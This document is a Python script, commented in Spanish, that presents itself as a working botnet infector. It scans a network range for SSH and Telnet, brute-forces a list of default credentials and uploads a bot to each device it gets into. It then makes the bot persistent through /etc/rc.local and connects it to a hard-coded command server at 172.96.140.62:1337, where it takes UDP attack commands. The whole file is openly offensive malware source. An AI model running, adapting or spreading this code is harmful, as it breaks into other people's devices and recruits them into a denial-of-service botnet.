#!/usr/bin/env python3
# real_infector.py - ESTE SÍ INFECTA
import socket
import paramiko
import telnetlib
import time
import sys
import random

# ===== CONFIGURACIÓN =====
CNC_IP = "172.96.140.62"
CNC_PORT = 1337
# =========================

# Credenciales que SÍ FUNCIONAN
WORKING_CREDS = [
    "admin:admin",
    "root:root", 
    "admin:password",
    "root:password",
    "admin:1234",
    "root:1234",
    "admin:",
    "root:",
    "ubnt:ubnt",
    "support:support",
    "user:user",
    "guest:guest"
]

def generate_bot():
    """Genera un bot que SÍ se conecta"""
    return f'''#!/usr/bin/env python3
import socket, time, sys, os, threading

CNC_IP = "{CNC_IP}"
CNC_PORT = {CNC_PORT}
BOT_ID = "bot-" + str({random.randint(10000, 99999)})

def connect_cnc():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((CNC_IP, CNC_PORT))
            s.send(f"BOT|{{BOT_ID}}\\n".encode())
            print(f"[+] Bot {{BOT_ID}} connected to CNC")
            return s
        except:
            time.sleep(5)

while True:
    try:
        conn = connect_cnc()
        while True:
            try:
                cmd = conn.recv(1024).decode().strip()
                if cmd == "PING":
                    conn.send(b"PONG\\n")
                elif cmd.startswith("UDP"):
                    conn.send(b"Attack started\\n")
                elif cmd == "STOP":
                    conn.close()
                    sys.exit(0)
            except:
                break
        conn.close()
    except:
        time.sleep(10)
'''

def infect_ssh(ip, user, password):
    """Infecta via SSH de VERDAD"""
    try:
        print(f"[*] Trying SSH {ip} with {user}:{password}")
        
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(ip, port=22, username=user, 
                   password=password, timeout=5)
        
        print(f"[+] SSH connected to {ip}")
        
        # Subir bot
        sftp = ssh.open_sftp()
        bot_code = generate_bot()
        
        # Crear archivo bot
        with sftp.open('/tmp/bot.py', 'w') as f:
            f.write(bot_code)
        
        # Hacer ejecutable
        ssh.exec_command('chmod +x /tmp/bot.py')
        
        # Ejecutar bot
        ssh.exec_command('cd /tmp && nohup python3 bot.py > /dev/null 2>&1 &')
        
        # Hacer persistente
        ssh.exec_command('echo "cd /tmp && python3 bot.py &" >> /etc/rc.local')
        ssh.exec_command('chmod +x /etc/rc.local')
        
        sftp.close()
        ssh.close()
        
        print(f"[✅] {ip} INFECTED via SSH!")
        return True
        
    except Exception as e:
        print(f"[-] SSH failed: {e}")
        return False

def infect_telnet(ip, user, password):
    """Infecta via Telnet"""
    try:
        print(f"[*] Trying Telnet {ip} with {user}:{password}")
        
        tn = telnetlib.Telnet(ip, port=23, timeout=5)
        
        # Esperar login
        time.sleep(1)
        
        # Login
        tn.write(user.encode() + b"\n")
        time.sleep(0.5)
        tn.write(password.encode() + b"\n")
        time.sleep(1)
        
        # Verificar login exitoso
        response = tn.read_very_eager().decode(errors='ignore')
        
        if "login" in response.lower() and "incorrect" in response.lower():
            tn.close()
            return False
        
        print(f"[+] Telnet connected to {ip}")
        
        # Crear bot simple
        tn.write(b"cd /tmp\n")
        tn.write(b"echo '#!/bin/sh' > start.sh\n")
        tn.write(b"echo 'while true; do' >> start.sh\n")
        tn.write(f"echo '    python3 -c \"import socket,time;s=socket.socket();\\\n".encode())
        tn.write(f"    try:s.connect(('{CNC_IP}',{CNC_PORT}));\\\n".encode())
        tn.write(b"    s.send(b\\\"BOT|infected\\\\n\\\");\\\n".encode())
        tn.write(b"    while True:\\\n".encode())
        tn.write(b"        data=s.recv(1024);\\\n".encode())
        tn.write(b"        if b\\\"UDP\\\" in data:s.send(b\\\"OK\\\\n\\\")\\n".encode())
        tn.write(b"        time.sleep(1)\\n".encode())
        tn.write(b"    except:time.sleep(10)\\n".encode())
        tn.write(b"    done' >> start.sh\n".encode())
        
        tn.write(b"chmod +x start.sh\n")
        tn.write(b"./start.sh &\n")
        
        tn.close()
        print(f"[✅] {ip} INFECTED via Telnet!")
        return True
        
    except Exception as e:
        print(f"[-] Telnet failed: {e}")
        return False

def scan_and_infect(ip_range):
    """Escanea e infecta DE VERDAD"""
    print(f"\n[⚡] ESCANEANDO: {ip_range}")
    print(f"[⚡] CNC: {CNC_IP}:{CNC_PORT}")
    print(f"[⚡] Credentials: {len(WORKING_CREDS)}\n")
    
    from ipaddress import ip_network
    
    # Generar IPs
    network = ip_network(ip_range, strict=False)
    ips = [str(ip) for ip in network.hosts()]
    
    print(f"[*] Scanning {len(ips)} IPs...")
    
    for ip in ips[:100]:  # Solo 100 IPs para ser rápido
        print(f"\n[*] Trying {ip}")
        
        # Probar SSH
        if check_port(ip, 22):
            print(f"[+] {ip}:22 OPEN (SSH)")
            
            for cred in WORKING_CREDS:
                if ':' not in cred:
                    continue
                    
                user, passw = cred.split(':', 1)
                
                if infect_ssh(ip, user, passw):
                    print(f"[🎯] BOT INSTALLED on {ip}")
                    print(f"[🔗] Connecting to CNC: {CNC_IP}:{CNC_PORT}")
                    break
        
        # Probar Telnet
        if check_port(ip, 23):
            print(f"[+] {ip}:23 OPEN (Telnet)")
            
            for cred in WORKING_CREDS:
                if ':' not in cred:
                    continue
                    
                user, passw = cred.split(':', 1)
                
                if infect_telnet(ip, user, passw):
                    print(f"[🎯] BOT INSTALLED on {ip}")
                    print(f"[🔗] Connecting to CNC: {CNC_IP}:{CNC_PORT}")
                    break
        
        time.sleep(0.1)  # Pequeña pausa

def check_port(ip, port):
    """Verifica puerto"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((ip, port))
        sock.close()
        return result == 0
    except:
        return False

def main():
    print("\n" + "="*60)
    print("    🦠 REAL INFECTOR v1.0")
    print("    Este script SÍ infecta dispositivos")
    print("="*60)
    
    # Pedir red a escanear
    if len(sys.argv) > 1:
        ip_range = sys.argv[1]
    else:
        print("\n[*] Enter network to scan (e.g., 192.168.1.0/24): ")
        ip_range = input().strip()
        
        if not ip_range:
            ip_range = "192.168.1.0/24"
    
    # Instalar paramiko si falta
    try:
        import paramiko
    except ImportError:
        print("[*] Installing paramiko...")
        import subprocess
        subprocess.run([sys.executable, "-m", "pip", "install", "paramiko"])
        import paramiko
    
    # Iniciar infección
    scan_and_infect(ip_range)
    
    print("\n" + "="*60)
    print("[✅] INFECTION COMPLETED")
    print(f"[*] Check CNC: {CNC_IP}:{CNC_PORT}")
    print("[*] Use 'list' command in CNC to see infected bots")
    print("="*60)

if __name__ == "__main__":
    main()
